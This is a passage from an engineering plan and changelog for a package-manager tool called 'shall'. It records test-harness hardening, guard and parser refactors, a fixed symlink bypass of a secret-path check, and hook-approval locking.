      and two witnesses, because the Windows harness genuinely has two — `pkg-binary` and
      `registry-value` — and a floor read off the container's ten would report it as broken) and
      a **control** that each harness's first tag is on both sides, so the check can tell a
      witnessed tag from an unwitnessed one rather than only ever answering "nothing is
      missing". **Verified by mutation**: deleting the `witness dir-dst` line turns it red and
      names the tag.
    - **The lifecycle verified directly**, on the real binary: declare `dir:` in a reached
      module → sync creates it at mode 700 → drop the declaration → sync removes it. The
      `gone_ok` that was red on eight legs now scores.

### Tier 14c — what each section ran (`PLAN.md` #99): BUILT

29. ~~**A harness section that stops running is invisible.**~~ **BUILT, both halves** (the tally
    2026-09-29, the floor 2026-09-30). `crash/groupkill` lost 10 of its 10 checks on `ubuntu`
    (CI 36515002965), reported one `soft` line, and the run still ended `pass=391 fail=1 soft=5` —
    green, and eight checks short of the 405 the previous `main` ran on the same image. The `soft`
    was **right**: the SIGKILL landed outside the transaction window, so nothing exercised
    recovery. What was missing is the count the `soft` did not carry.

    - **The per-section tally, printed in the RESULT block** as `shall-it-section: <name> <n>` plus
      a `TOTAL`, grep-able from any build log without downloading and diffing two runs. 26
      sections, credited by every predicate that scores a check, so the count is a fact about the
      run rather than something to be reconstructed afterwards. **Verified against the total**:
      `TOTAL 236` against `pass=236`, and per-section figures matching the CI legs.
    - **The floor, and the file is `scripts/section-floor.txt`.** An absolute count per host class
      per section, in the shape `CAUGHT_FLOOR` already holds for the other direction of the same
      blindness: a rate cannot tell "the checks got stronger" from "the checks were deleted", and
      a count that ran cannot tell "the harness grew" from "a section stopped". Host-class keyed
      because the honest number is a property of the machine — `Real lifecycle` measures 125 on
      `tools` and 0 on `gentoo`, `Snapshot -> mutate -> restore` 8 on `storage` and 0 on the other
      ten, the SIGKILL section 41 where the fixture installs and 3 where it does not.
    - **A `soft` is not an excuse, and the reason is the whole difficulty.** A `soft`-bound record
      carries the count it excuses down to AND the text of the `soft` that excuses it, and is
      honoured only when the run measured at least that count and printed that text in that
      section this time. The count binds because losing nine checks and losing ten are different
      findings; the text binds because a reason written for one image's cause must not carry
      another's. Five lines carry one today, and all five are the harness's own fixture: either
      the control sync did not install `pv dos2unix ncdu`, or the kill landed outside the
      transaction window. **The ubuntu case in the finding above has no line, and would fail.**
    - **The input was measured where the account could not produce it locally**: 286 numbers read
      off four runs of the tally across the whole matrix (36550745873, 36606109539, 36676516988,
      36696775008), each the highest its class has measured. `gentoo`, `guix`, `slackware` and
      `tools` are in two of the four — they are the slow images — and the file says so, because
      those are the least-supported numbers in it and the first worth re-measuring.
    - **Mounted wherever the lifecycle floor is**, and that is enforced rather than trusted:
      `every_container_leg_that_runs_the_harness_mounts_every_floor` now scans a LIST of floors
      across `ci.yml`, `run.sh` and `release-check.sh`, because the second file is exactly the one
      a "mount it where it looks like the gate" edit would have missed.
    - **Tested by mutation, both directions, and watched red.** `harness-logic-test.sh` drives the
      lifted functions through ten cases: the control, a silent shortfall (fails), the same
      shortfall announced (excused, loudly), the same `soft` below the bound (fails), a `soft` the
      run did not print (fails), the same `soft` in another section (fails), a section above its
      record (passes, prints the `sed`), a class with no record at all (fails), a class with no
      line for one section (neither, and says what to add), and `SMOKE_ONLY` (neither). Five
      mutations of the harness were fed to it and each was caught by the case it was written for.

    **Not done, and it is half of Q12's rule 6 rather than a detail.** The Windows and macOS
    native sweeps print no per-section tally, so the file holds nothing for them and the gate is
    in force on neither. Porting the tally is the prerequisite; the test says so on every run
    rather than letting the absence read as coverage. And the Windows harness is the half of the
    whole ratchet family that has never had this question asked.

    **A latent bug this surfaced, which is the same family as #40's.** With the tally in, the
    fail-everything stub grew a survivor: `the plan file exists`. It had been passing or failing
    depending on whether an earlier run left `/tmp/shall-it-plan.json` behind, because the path is
    fixed and nothing in the harness clears it — **a presence assertion over an artifact the run
    is supposed to create, which is not a claim about this run at all.** Removed before the
    command that writes it, which is what the `bundle → restore` section beside it already did and
    is now the model. It also moved the do-nothing rate (102 → 101 survivors), so the check had
    been reading the previous run on both stubs.

### Tier 13 — a survival proof needs an arrival (`PLAN.md` #39): BUILT (first batch)

27. ~~**The harness is roughly half totem: over half its checks cannot see the product absent.**
    ~~ **BUILT, batch 1 of the absence/restraint family (2026-09-28).** The mutation gate ran
    the container harness against a do-nothing `shall` and 106 of 187 checks passed anyway.
    Most of those are honest exit-code checks whose EFFECT is asserted next to them, and the
    instrument's own header says so. The class that is not honest is **a presence assertion over
    something the machine shipped before the run** — and what made it a defect rather than a weak
    check is that *the verdict moved with the host*: the same harness, the same stub, read `PASS`
    on a box that already had `jq` and `FAIL` on a clean runner, because the box had one either
    way.

    - **`stays_ok`, the presence twin of `gone_ok`**, in both harnesses. It refuses to score a
      survival claim for a subject the run never saw *arrive*, and "arrived" is the harness's
      existing `G-3` test — *the name resolves somewhere it did not resolve before* — so a
      machine that shipped the canary is refused by `assert_binary_reachable` rather than by a
      second new way to go red.
    - **The family, swept rather than patched**: `$PKG is still installed after unmanage`,
      `clean-cache … without removing a package`, `$PKG is reinstalled, not left removed`, the
      section-10 `witness pkg-binary` (which witnessed the *host's* copy and read Shall's
      removal as proof), and `python3 still installed after adopt` — which is now gated on adopt
      having taken a row at all, this file's own "a bound over an empty set is not an assertion"
      rule applied to the case it had not been applied to.
    - `check absent` and `protected` in both harnesses became `grep_ok`: their names claim what
      Shall **prints**, and an exit code of 0 is the same observation as an absence of output.
    - **The harness now owns `modules/imperative.txt`** instead of assuming `shall init` made it.
      Every declaration in 14b/14c is appended with `>>`; where `init` did not scaffold, both
      sections ran with no declaration in the file and the only evidence was a dozen
      `No such file or directory` lines between checks that still reported `PASS`.
    - **Measured, host, `apt jq`** — do-nothing 106/187 (566) → **101/187 (540)**;
      fail-everything 11 survivors (59) → **8 (43)**, caught 175 → 178, which is what closes a
      pre-existing shortfall against the `FAIL_CAUGHT_FLOOR` of 178 without lowering it. Ceilings
      ratcheted `600 → 550` and `70 → 60`, both set above what was measured here rather than at
      it. Against the real binary: `pass=235 → 234`, `fail=6 → 6`, `soft=19 → 21` — the two
      extra softs are the two proofs that correctly report themselves unmeasured when adopt took
      no row and nothing was installed.

    **Batch 2 — the crash direction, and the reason it is the same defect** (`#157`, 2026-11-10).
    Batch 1 asked whether a check can see the product absent; this asks whether it can see the
    product **crash**. `grep_ok` asserted a sentence and took the status from the pipeline's last
    command, so a `shall` that printed its first line and then died — exit 1, 3, or 124 — scored a
    PASS. The predicate now requires an ANSWER (`answered`: 0 or 2, named once and shared with
    `answers`), and the checks that meant *refused* became a third word, `refuses_saying`
    (exit 3 **and** the sentence), because `refuses_with_3` cannot see the reason and `nok_saying`
    accepts a crash that printed the right words. Both harnesses, plus `harness-logic-test.sh`
    driving six cases per file — and one of them found a bug in the fix: the new capture file was
    `/tmp/it.out`, which the `repo list` check passes to itself as `cat /tmp/it.out`, so the
    predicate truncated the file its own command was reading and `void` went red on a sentence the
    product had printed. It captures into `/tmp/it.grep.out` now and the case is pinned.
    **Measured on `void`, full run:** 356 checks, `pass=356 fail=1 soft=7` before the fix, the one
    failure being `repo list` above; after it, the only rc-shaped failure in the sweep was the
    unadopted-machine ratio (exit 3 asserted as an answer), now `refuses_saying`. No section
    tally moved.

    **And the instrument was dumping cores on the operator's machine** (`#159`). The old `grep_ok`
    piped into `grep -q`, which closes the pipe on the first match; `shall completions <shell>`
    writes through `clap_complete`, which `expect()`s every write, so that closed pipe panicked
    with a message `core::stdio` does not recognise — and `panic = "abort"` made it a SIGABRT.
    Five core dumps in one session of harness runs, on the host's systemd-coredump, which is what
    the desktop notification was about. The completions are generated into a buffer and printed
    now, so the closed stdout is the one the hook already answers.

    **And the harness's own fixtures were writing to the operator's machine** (`#158`). The old
    `grep_ok` piped into `grep -q`; separately, `tests/e2e/dry_run_tests.rs` ran `schedule add`
    for real inside a fixture that redirected `SHALL_CONFIG_DIR`/`SHALL_DATA_DIR` and nothing
    else, while a unit goes to `dirs::config_dir()` — so every run of the suite installed a real
    `shall-nightly.service` in the owner's `~/.config/systemd/user`. Thirty fixtures had the same
    shape; all thirty now name `HOME`/`XDG_*`, and `review::a_fixture_that_redirects_one_root_redirects_them_all`
    is the gate that keeps the thirty-first from repeating it. The two fixtures that snapshot a
    tree were found by the suite going red on `adopt` writing cargo's own config under `HOME`:
    the home is isolated *beside* the fixture now, not inside it.

    **Not in this batch, and it is the larger half of the issue**: section 16's content claims
    (`profile create scaffolds one`, `module show reads it back`, `export writes native
    manifests`, `bundle packs the config`, `search finds something` and about forty more) still
    assert only that a command exited 0. Each is a `grep_ok` away from being a real assertion,
    and the patterns have to be read off a real backend's output per image rather than guessed.
    Rule `II.23` extended with its presence direction, rationale `V.153`. No new decision: this
    is the existing rule applied, not a new ruling.

### Tier 12 — the removal token cannot be minted (`PLAN.md` #35): BUILT

26. ~~**`Reaped::for_reason` is a public mint that ignores its reason.**~~ **BUILT (ruling
    2026-09-28).** 44 call sites, and the doc's "grep for it: the list of places that do not ask"
    was a review procedure over a constructor that anyone could call. The fields stay private and
    gain `allowed` — the count the guard cleared — with `authorises(n)` for the question a removal
    path asks. **Rollback and `heal` ask the guard** through `enforce_own_work`: protection and
    OS-essentials apply, the ceilings do not (a compensation refused for exceeding `max_removals`
    strands the machine half-changed), and the answer is all-or-nothing with the refusal naming
    the package. Unit tests use a `#[cfg(test)]` constructor; the integration suite asks for real.
    `an_escape_hatch_names_something_that_exists_tests` is replaced by
    `a_removal_token_cannot_be_minted_tests`, which asks a question about types rather than about
    prose. Rule amended in `II.10`, rationale `V.214`, decision `C3`.

### Tier 11 — a read that failed is its own answer (`PLAN.md` #78): BUILT

25. ~~**One `info()` failure aborts the whole plan.**~~ **BUILT (ruling 2026-09-28).**
    `spec_is_missing` returned `Err` and its fan-out `?`\ d that out, so one manager having a bad
    moment meant no declaration on the machine was planned — against II.7b, which already says a
    manager that could not answer does not fail a sync. **Neither wrong answer is available**:
    reading it as absent schedules an install for every package the manager holds (a transaction
    of no-op successes one failure rolls back), and reading it as installed reports
    `already up to date` over a declaration nobody looked at. So a third answer: schedule nothing,
    name it, under a `CouldNotAsk` skip row with its own advice, counted in "declarations this
    run could not act on". **Exit 0.** The removals half is unchanged, because that is where the
    opposite guess is the safe one. **`[query] retries`, default 0**, on the planner's reads.
    Rule `II.67`, rationale `V.213`, decision `C2`.

### Tier 10 — `watch` watches the repo (`PLAN.md` #77): BUILT

24. ~~**`watch --on-change` is blind to everything but `modules/`.**~~ **BUILT (ruling
    2026-09-28).** `manifest_signature` took a `modules` directory and compared size and mtime,
    so a profile switch, a `priority` reorder, a `vars/` edit, an `adapters/` row,
    `preferences.toml` and hooks changed the machine's behaviour and none of them woke the
    daemon. **Any file in the config repo, hashed**, minus `.git/` and `locks/` — the second
    because the sync `watch` runs writes it, and a fingerprint that includes it is a daemon that
    reconciles for ever — plus the user's own `.shall-watchignore` in a deliberate subset of
    `.gitignore`'s language. The tick **names what changed**, five at a time. Rule `II.66`,
    rationale `V.212`, decision `C1`.

### Tier 9 — a path guard asks where the path lands (`PLAN.md` #76): BUILT

23. ~~**The secret-into-the-repo guard is bypassable through a symlinked parent.**~~ **BUILT.**
    `refuse_target_in_repo` canonicalized the destination only when the file existed, and a first
    install is the only time a new line runs — so the case that needed resolving compared strings,
    and `link:@decrypt=@target=/tmp/shortcut/token` with `/tmp/shortcut` a symlink into the repo
    put a plaintext where `sync` would commit it. **`is_outside_home_for_user` had the same
    comparison with the opposite polarity**, so the outside-home confirmation was skipped for a
    write into the user's own dotfiles. Both now resolve the deepest existing ancestor and keep
    the rest, through `Validator::resolves_within` — the walk `core::validator` already used for
    forbidden paths — and **fail closed**. Rule `II.65`, rationale `V.211`.

### Tier 8 — a download is staged, and a failure keeps the artifact (`PLAN.md` #75): BUILT

22. ~~**A transfer that dies part-way must not remove the binary that was working.**~~ **BUILT
    (ruling 2026-09-27).** `core::download` owns two phases: `stage_capped` streams to a
    `<name>.shall-part` sibling, the caller verifies the checksum and any permission change
    there, and `Staged::commit` renames. `appimage:`'s hand-rolled copy is deleted, and the rename
    scan is widened to the streaming spelling it had never seen. A fixed sibling rather than a
    pid-suffixed temp, because the commit has to stay on one filesystem and `shall.lock` means two
    runs cannot share a destination; a `SIGKILL` leftover is cleaned on entry. A failure names the
    artifact it left in place. Rule amended in `II.55`, rationale `V.210`, decision `O1`.

### Tier 7 — a backend's standing is a positive claim (`PLAN.md` #37): BUILT

21. ~~**Absence from an exemption list is not a lifecycle.**~~ **BUILT (ruling 2026-09-27).**
    `is_proven` was the absence of a complaint, so a backend nobody had written anything about
    read *proven* — and six rows in `builtin_backends.toml` say `UNVERIFIED:` over their listing
    bytes while four of them are canaried. **One axis** (`P1`): a backend is proven when a
    harness has driven it (`DRIVEN`, a positive list) *and* its bytes were captured. `UNPROVEN`
    stays at ten receipts and does **not** grow, because the four conflicted rows are driven and
    a receipt saying "no harness has run it" would be false; they are unproven for the other
    reason, derived from the ledger rather than typed. `check health` prints which. Rule `II.64`,
    rationale `V.209`.

    **What it costs, stated:** four working backends read unproven, one of them on a matrix
    image. `UNVERIFIED_CEILING` is 6 and only falls; capturing four sets of real bytes takes it
    to 2, and `a_captured_row_a_harness_drives_reads_proven` exists so the fix cannot be "mark
    everything unproven".

### Tier 6 — one list of phases, and the converged path on it (`PLAN.md` #34): BUILT

20. ~~**A converged `sync` runs the phases, not a copy of the phases that had a teardown.**~~
    **BUILT.** The "nothing to do" branch of `verbs::sync::reconcile` called `extras().changes`,
    `extras().reconcile` and `execs().apply` itself, and reached nothing else — so on the one
    path every settled machine takes, `dependents:`, `dotfiles:`, `firewall:` and `schedule:` did
    not run, and neither did a converged `sync --dry-run` preview them. The branch now calls
    `apply_non_package_phases`, and `Phase::Execs` returns its undo count so the summary on that
    path still counts a teardown (`tests/phase_is_the_sync_order_tests.rs::
    the_converged_fast_path_goes_through_the_one_phase_list` scans the branch for a second
    implementation, and `tests/exec_lifecycle_tests.rs::
    deleting_the_last_exec_line_runs_its_undo_through_the_sync_verb` drives the behaviour the
    branch exists for). Maintenance stays where it was: a run that changed nothing still does not
    expire leases or autocommit.

### Deferred by ruling (build later, on a trigger — not now)

- **K18 — atomic-swap option**: lands with the first backend that actually exposes atomic swap;
  not added as a dead key now.

---

## What already exists (written against branch `v6`, which is now `main` — the sole branch)

Four stages of the old plan are committed. **Read this before deleting anything.**

| | commit | fate |
|---|---|---|
| **Stage 1** — the guard, backend manual-listing labels, apt `showmanual`, conda `--from-history`, essential parsing, `unmanage` | `47f82b6` | **Keep.** Becomes Phase 3's foundation. The `ManualListing` taxonomy and `guard::protection_of` are the right shape. |
| **Stage 2** — `Migrator::discover()`, one crawl shared by migrate and audit, `manual_source()`, atomic manifest write | `9847544` | **Keep.** Becomes `adopt` (II.9). **Except** its protected-skip — see II.9, E7. |
| **Stage 3** — harness config isolation, the `okf` coverage ratchet, the JSON-check fix | `d1b1edc` | **Mostly superseded.** The harness is rebuilt in Phase 5. Keep the isolation and the ratchet idea. |
| **Stage 4** — the `-g` overlay model, `wish_dirs()`, `config_root()`, `is_reserved_manifest` | `fb9f08c` | **Thrown away.** Phase 0 deletes `-g` entirely. This is real work that this design discards, knowingly (V.1). |

**Stage 4 is a deliberate write-off.** It correctly fixed `-g` by making it additive; the
new model deletes the flag instead. Do not try to preserve it.

## Phase 0 — Delete

> **DONE — re-verified by grep 2026-07-26, and this block is kept because of what it used to
> say.** It read "not done" through three audits while the tree caught up with it. It is now
> quiet everywhere it pointed:
>
> | it said | today |
> |---|---|
> | `groups_dir` ≈51 refs | **1**, and it is a comment in `insight.rs:399` saying what the code *used to* crawl |
> | `prune` and `migrate` still live (606 lines) | **gone.** No `Commands::Prune`, no `Migrator`; the surviving `prune_with_policy` is snapshot retention (II.13), not the deleted command |
> | `local.txt` still has readers (`insight.rs:418` `line_declares`) | **gone.** `line_declares` does not exist; every `local.txt` hit is a test fixture or a comment |
> | `keep.txt` / `_active_profiles.txt` dead | still dead, and now only named in comments explaining why |
>
> **Every II.17 entry is quiet in live code.** `group:`, `include:`, `host-*.txt`,
> `bloatware.txt`, `policy.toml`, `locks.json`, `ghosts.json`, `locksig.rs`, `prune_on_sync`,
> `prune_scope`, `protect_imperative`, `purge_orphans`, `cache_ttl`, `confirm_destructive`,
> `remove_bloatware`, `timeshift_path`, `backend_priority`, `enabled_backends`,
> `hostname_backends`, `default_backend` — each remaining hit is a comment recording the bug it
> caused, and `the_template_documents_no_setting_that_would_disarm_the_guard` (`main.rs:6230`)
> holds four of the dangerous ones out of the shipped template by test. `github_token` moved to
> the environment exactly as II.17 says (`github.rs:801` reads `GITHUB_TOKEN`).
>
> **The comment count: RE-MEASURED 2026-07-26.** `src/` carries **9,572 comment-block lines**
> (`grep -rhE '^\s*(//|/\*|\*)' src/ --include=*.rs`), up from the 8,896 estimated on 2026-07-26
> and the ~884 measured on 2026-07-16 against a much smaller tree. The 884 figure is historical.
> **The marketing/self-congratulation subset is confirmed swept:** a grep for the sales vocabulary
> (`blazing`, `world-class`, `enterprise-grade`, `mission-critical`, `high-performance`, `seamless`,
> `bulletproof`, `rock-solid`, `lightning-fast`, `state-of-the-art`, …) finds **nothing**, which is
> the R1–R23/R7 and F5 passes holding; the only two `magic` hits are pejorative (`dotfiles.rs`:
> "deciding by extension is magic that silently writes plaintext"), i.e. a constraint, not praise.
> **Swept 2026-07-26** for the two classes a grep does reach. *Citation-as-explanation* — a comment
> whose whole content is a spec reference — went from 13 to 4, and those 4 close a sentence that
> states the constraint. *Restatement* — a comment that respells the identifier under it — was found
> by identifier-overlap: 64 flagged, 10 real and deleted (`/// Shall Version Identifier` over
> `pub const VERSION`), the rest kept, because `cli/args.rs`'s doc comments **are** the `--help`
> text. `src/` is at **9,593** comment lines.
>
> **What no grep measures** — a comment that narrates its block without echoing an identifier —
> stays a per-comment judgement call over 9,593 lines. **It is not claimed as done.**

**Pure subtraction. Nothing new can break. Tests stay green except those testing deleted
features.** Do this first so nothing is carefully ported that was about to be deleted.

Delete everything in II.17. Delete the ~884 marketing comments. Delete every legacy branch
(`generation.rs` bare-filename keys, the `<name>/`-directory profile form).

**Exit:** `cargo test` green. Codebase measurably smaller. Report the line count removed.

## Phase 1 — One parser and the grammar

> **DONE — the unification landed, re-measured by grep 2026-07-26.** This block spent three
> audits saying "half done", each time with a smaller number, and the last two of those numbers
> were already stale when written. **Every `backend:name` splitter in the tree now either is the
> grammar or validates against the registry:**
>
> | site | what it splits | why it is not C13 |
> |---|---|---|
> | `config/grammar/statement.rs:366`, `:660` | the real thing | **it is the one parser** |
> | `config/parser.rs:226` (`split_removal_target`) | a removal target | consults the registry before trusting the prefix |
> | `app/context.rs:1336` | `repo:<backend>:<spec>` from Shall's own extras ledger | `registry.get(backend)` on the next line, and errors by name if absent |
> | `core/extras_lock.rs:62` | an extras-ledger key Shall wrote | not a user-authored line at all |
> | `model/resolve.rs:964` | the name half of an already-resolved key | the backend half was decided upstream |
> | `parsers/ecosystem.rs:298` | `name:ver` | not a backend prefix |
> | `app/eval.rs:76`, `config/grammar/error.rs:39`, `model/kernel.rs:103` | `file:line`, dkms output | not package syntax |
>
> **The prior citations rotted in the direction this document never errs in — the tree got
> better and the doc did not notice.** `insight.rs`'s splitter, `manifest.rs`'s and `main.rs`'s
> are all gone, and `resolver.rs:212` stopped parsing anything in Phase 2d. That is the tripwire
> working, not licence to trust the next count without running it.

**C13 and the grammar are one job, not two.** The grammar *is* the parser; unifying five
parsers against the old grammar just to rewrite them is work done twice.

- One `backend:name` parser. **(re-measured 2026-07-16: EIGHT exist, SIX skip backend
  validation)** — including `resolver.rs:212`, the one that builds every `PackageSpec`.
  Only `split_removal_target` and one inline site at `main.rs:647` consult the registry.
  Every new prefix (`absent:`, `repo:`, `shim:`, `schedule:`, `re:`) is a thing a
  non-validating parser reads as a backend name. *(The first draft said five and three.)*
- Reserve `re` against the onboarder's custom backends.
- `{ }` blocks. Header decides body kind (keyword → lines, declaration → options).
- Comments: whole-line, trailing on statements, **never inside block values**.
- Options: short form (no commas), block form (verbatim to EOL), repeated key = list.
- `@2.0` → error. `@requires=bar` (bare) → error.
- **Unknown line → error**, naming file, line, and what was expected.

**Exit:** unit tests for every grammar rule above, including every error case.

> **Three II.2 rules had no implementation (audited 2026-07-17). ALL THREE now closed (Phase
> 2q) — the audit was right, and each is now enforced with a test.**
>
> - **~~`@until` "on `absent:` only" is not enforced~~ — FIXED (Phase 2q).** `validate_options`
>   now takes an `absent: bool` (threaded from the `absent:` branch of `parse`), and a present
>   line carrying `@until` is refused, naming the file and line, with a hint pointing at
>   `@expires`. Test: `until_on_a_present_line_is_refused`. `apt:jq@until=…` no longer parses
>   clean. *(The comment that "read exactly like a check" is now a check.)*
> - **~~II.2's option-key table is not a whitelist~~ — was already FIXED by S19 (Phase 2l).**
>   `validate_options` rejects any key not in `PACKAGE_OPTION_KEYS` (plus the `*_install`
>   suffix). `apt:jq@versionn=1.6` errors, listing the real keys. Test:
>   `an_unknown_key_lists_the_real_ones`. This audit bullet was stale by the time it was written.
> - **~~`link:` cannot take a Windows path~~ — FIXED (Phase 2q).** The expression check now runs
>   only when the line does *not* open with a typed-statement prefix (`starts_with_statement_prefix`
>   guards `absent:`/`repo:`/`shim:`/`schedule:`/`service:`/`link:`). `link:C:\Users\me\.vimrc`
>   parses as `Statement::Link` again; a bare `editors | fonts` is still an `Expr`. **II.4's set
>   math no longer eats II.2's statements.** Test: `a_link_with_a_windows_path_is_a_link_not_an_expression`.
>
> Also, two smaller findings, both now resolved/tracked:
> - **~~`statement.rs:66` calls the enum "II.2's full list" but it includes II.4's set ops~~ —
>   FIXED (Phase 2x):** the doc comment now says it is the union of II.2's statements and
>   II.4's set-math, not "II.2's full list".
> - ~~**`schedule:NAME` "(only in `schedules`)" has no file-context check — it parses in a
>   module.** Still true, and it is **part of wiring `schedule:` at all**, which is unbuilt:
>   the layout has `schedules_file()` but the resolver never reads it, so `schedule:` only ever
>   lands in `extras` and `sync` warns it is unapplied (S12).~~ — **DONE (verified 2026-07-20).**
>   S21 wired the scheduler on 2026-07-17; `resolve.rs:303-305` reads `schedules_file()`, and the
>   file-context check is at `resolve.rs:516` with a test at `:982`. The warning this passage
>   cites was deleted in the `rebuild` session. **A live `[schedules]` table still exists in
>   `Config` beside the file, so there are two schedule stores** — see the audit.

## Phase 2 — The model (the cliff)

**Cannot be split.** Everything above the seam breaks at once. Do not run two models behind
a flag — that is the "two ways to do one thing" disease, done to ourselves.

- The layout (II.1). `modules/`, `profiles/`, `active`, `priority`, `schedules`, `locks/`,
  `preferences.toml`.
- The resolver (II.7): profiles choose, lazy parsing, conflicts are errors, the layering
  rule, dated lines.
- Profile set algebra, resolved at read time. **No `_active_profiles.txt`, no
  materialization.**
- `PackageSpec` gains **present/absent**. That is the only new thing the desired-state map
  can't already carry.
- Ordering phases in the planner: repos → index refresh → packages → dependents.
- The command surface (II.8).

**The seam:** everything upstream produces `HashMap<backend, Vec<PackageSpec>>`; everything
downstream consumes it. `src/backends/` (11,193 lines), `src/core/` (4,499), and
`src/parsers/` (2,275) — **~45% of the codebase — never notice this happened.**

**Exit:** the harness green on one distro.

> **Exit-condition ordering, resolved (2026-07-17).** This exit collides with Phase 5, which
> *rebuilds* the harness for the new model — you cannot run "the harness" green on the new model
> before Phase 5 makes one that understands it, and the old harness asserts the old
> (pre-seam) surface. So the exit splits in two, honestly:
> - **The model-side of Phase 2 is complete** — every checklist box is `[x]`, 521 unit/integration
>   tests pass, clippy is silent, and the command surface, resolver, ordering phases and
>   deletions are all verified against the binary. That is everything Phase 2 *builds*.
> - **The green-harness-on-one-distro gate is carried to Phase 5/6**, which own the harness
>   rebuild (Phase 5, first bullet) and the five containers (Phase 6). It is not skipped — it is
>   filed where the harness it names actually exists. The two functional follow-ups found here
>   (**S20** extras-drift → Phase 4, **S21** `schedule:` wiring → Phase 5) are tracked in VI.2, so
>   nothing about "the model" is left implicit in this decision.

## Phase 3 — The guard

- 16 → 9 (II.10). One decision function. *(The first draft said five, then six. The owner
  chose to keep all three orphaned `policy.toml` rules rather than delete them — V.43.)*
  **Audited 2026-07-17 — the starting point is not what II.10 implies.** Four of the nine are in
  `guard.rs` (`protected_packages`, `unprotected_packages`, OS-essential, `max_removals`); four
  are in a **separate `Policy` struct** (`app/policy.rs`) loaded from `groups_dir/policy.toml` —
  **a file II.17 deletes** — with `require_snapshot`/`deny_vulnerable` enforced ad-hoc in
  `main.rs:3176`/`:3181` rather than in any guard; and ~~**`max_installs` does not exist anywhere
  in `src/`**~~ — **DONE (install ceiling): `Config::max_installs` (default 0 = unset) +
  `guard::enforce_installs` + `Objection::TooManyInstalls`, enforced at the one sync choke point
  (`SyncEngine::sync`), with `--allow-mass-install` (CLI-only, mirrors `allow_mass_removal`). Five
  tests.** ~~`policy.rs:25` also has a **tenth rule the spec never mentions**
  (`allow_backends`).~~ **DONE — `allow_backends` deleted, not migrated: the `priority` file is
  what "only these backends" means now (V.15).** **"One decision function" is the work, not the
  summary:** ~~today there are three (`guard::protection_of`, `guard::inspect`,
  `Policy::check_specs`)~~ — **DONE (consolidation): `policy.rs` is deleted and its four rules now
  populate `GuardSettings` (the `[guard]` table, their II.17 home). The guard owns the spec-level
  checks — `guard::inspect_desired` → `Objection::Denied`/`Unpinned`, rendered by
  `describe_objection`; `require_snapshot`/`deny_vulnerable` stay in `enforce_policy` (they need
  the snapshot provider + audit report) but read `config.guard` and share the violation list.
  `enforce_policy` and `handle_policy` read `[guard]`, not `policy.toml`.** `Objection`
  (`guard.rs`) ~~has **two variants**~~ **now has five (`Protected`, `TooMany`, `TooManyInstalls`,
  `Denied`, `Unpinned`).** ~~`--allow-mass-install` (II.10:578) does not exist either.~~ **DONE.**
  ~~**Remaining mechanical step:** the four removal-count rules (`protected_packages`,
  `unprotected_packages`, `max_removals`, `max_installs`) still sit as top-level `Config` fields;
  renaming them under `[guard]` alongside the other four is all that is left of "one home".~~
  **DONE — all nine now live in the `[guard]` table.** The four moved into `GuardSettings` with a
  manual `Default` so the removal-safety defaults survive (an empty protected list or a zero
  ceiling there would silently disarm the guard); `is_empty()` stays scoped to the install/change
  rules only; the config template, `examples/config.toml`, `shall protected`, and the refusal
  messages all read/emit `[guard]`. **"Nine refusals, one home" is now literally true.**
- **Every removal path calls it.** ~~Today's misses: `uninstall` (C1), leases and `absent:`
  (C3), ghost-shell exit (C8), `clean`.~~ **Mostly DONE by architecture, verified 2026-07-17:
  plain `uninstall` undeclares then calls `handle_sync` → guarded (`GuardScope::Sync`); `absent:`
  becomes drift removed by sync → guarded; ghost-shell `suspend_for_session` calls
  `guard::enforce` explicitly (`main.rs:1222`); leases were deleted in Phase 2, so C3's lease
  half no longer exists. THE ONE REAL MISS IS `clean`** — it calls `clean_orphans` directly, and
  routing it through the guard needs a backend `list_orphans` capability (list intended orphans,
  check against protection, refuse if any is protected) that does not exist yet — a ~20-backend
  trait addition, its own chunk.
- ~~One lease-expiry implementation (C9 — two exist today with different semantics).~~ **Moot —
  leases were removed entirely in Phase 2 (the `lease` command, `LeaseArgs`, and both expiry
  paths are gone; timed absence is now the dated-line machinery, `@expires`/`@until`).**
- ~~The ratio check and `purge-undeclared` (II.11).~~ **DONE — `handle_purge_undeclared` prints the
  whole list, applies the ratio check (`[guard] purge_ratio`, 0.1 by default) with II.11's exact message before
  anything else, uses `enforce_deliberate` (protection + OS-essential apply, `max_removals` does
  not), takes a snapshot first or prints "THERE IS NO UNDO FOR THIS", and requires a typed
  count. Tests in `main.rs::purge_tests` (3/576 and 1/14 refused, 103/476 and adopted-Alpine
  allowed).** **`--skip-protected` DONE 2026-12-24 (owner ruling): without it the bare command
  still refuses the whole set with exit 3 on a protected package; with it the guard-blocked
  packages are kept and listed under a kept heading, and the allowed list alone is printed,
  vetted, confirmed by count and handed to the engine.**
- ~~`unprotected_packages` must beat OS-essential (B3 — the code clears the config rule, then
  falls through to the OS check, which fires anyway).~~ **DONE — `guard::protection_of` checks
  `unprotect_rule` first and returns `None`, before the OS-essential check runs; proven by the
  `unprotect_wins_over_the_os_essential_flag` test.**

**Exit:** a test per removal path proving the guard fires.

## Phase 4 — Locks and git

- `locks/` (II.6): version, resolved backend, frozen regex expansions, hook hashes.
  - **hook hashes — DONE (II.12 "the lock is the approval"), 2026-07-17.** New pure module
    `core/hook_lock.rs`: `HookLedger` (→ `locks/hooks.toml`, a `BTreeMap<hook_id, sha256>` that
    diffs cleanly), `hash_script`, `hook_id`, the `Verdict` enum (`Approved`/`New`/`Changed`),
    and the II.12 refusal message. `LuaHooks` gained `verify_all_approved()` — the supply-chain
    gate — called with `?` at the **top of `SyncEngine::sync`**, before any hook runs and before
    anything is touched, so a new or changed hook **stops the sync**; `-y` cannot skip it (the
    old `run_before_sync` swallowed its own errors, which is why the authoritative stop had to
    move here). `shall lock` now also approves hooks (`approve_all_hooks`) — the only writer of
    an approval, so approval stays deliberate. **What I checked:** `cargo build --all-targets` is
    clean; **11 unit tests written but NOT executed this session** (no-run constraint) — they
    cover hash stability/sensitivity, the New/Approved/Changed verdicts, identity isolation,
    re-approval, TOML round-trip, missing-file load, and both refusal messages. **Honest gaps:**
    (1) it currently hashes the **inline `config.hooks`** scripts (source tag `"config"`) — the
    whole-sync `before_sync`/`after_sync` kind. Per owner ruling 2026-07-17 that source **stays**
    (II.12's two kinds; `[hooks]` is off the delete list), so this is done and correct, not a
    to-be-migrated surface. **Still owed:** the *per-package* hooks (`before_install`/`after_install`,
    including module-attached ones from `github:x/y`) are not yet run through the ledger — the
    mechanism is identical and reusable, but that wiring is the remaining half. (2) `plan` does not yet show the trust
    block (II.12's "adds repository / runs script [approved|CHANGED]"). (3) **Behaviour change:**
